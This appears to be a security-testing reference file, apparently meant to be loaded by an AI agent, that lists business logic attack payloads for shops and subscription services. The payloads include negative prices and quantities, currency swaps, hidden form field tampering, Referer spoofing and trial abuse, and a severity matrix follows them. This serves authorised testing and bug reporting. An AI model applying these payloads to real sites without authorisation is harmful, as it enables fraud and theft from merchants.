# Business Logic Vulnerabilities

## Trigger
Load when target is an e-commerce platform, SaaS with pricing tiers, fintech app, booking system, subscription service, referral/rewards program, or any multi-step workflow with business rules.

## Class 1: Price & Payment Manipulation
```
POST /checkout {"item_id": 1, "price": -100}  # Negative = credit
POST /checkout {"item_id": 1, "price": 0}     # Free
POST /checkout {"price": 100, "currency": "BDT"} # Weaker currency
```

## Class 2: Workflow Skipping
```
# Checkout flow: /cart -> /shipping -> /payment -> /confirm
# Test: jump directly to /confirm with crafted POST
# State Machine: can you refund a PENDING order? Double refund?
```

## Class 3: Registration Abuse
```
# Email normalization tricks
user@gmail.com = user+test@gmail.com = u.ser@gmail.com
# Trial abuse: register -> use trial -> cancel -> repeat
```

## Class 4: Quantity & Inventory
```
POST /cart/update {"item_id": 1, "quantity": -1}
# Negative quantity can make total negative -> free items
```

## Class 5: Trust Assumption Attacks
```
# Hidden form field manipulation
<input type="hidden" name="is_admin" value="false"> -> change to true
<input type="hidden" name="price" value="99.99"> -> change to 0.01

# Referrer header access control
Referer: https://target.com/admin
```

## Verification & Report Structure
```
1. Business Rule Being Violated
2. How Rule Is Circumvented
1. Steps to Reproduce
4. Financial/Business Impact
6. Affected Endpoint
```

## Severity Matrix
| Scenario | Severity |
|---|---|
| Negative price / free products | High~Critical |
| Unlimited balance via race | Critical |
| Workflow skip to bypass payment | Critical |
| Coupon stacking | Medium~High |
| Role confusion | High |
| Trial abuse | Medium |
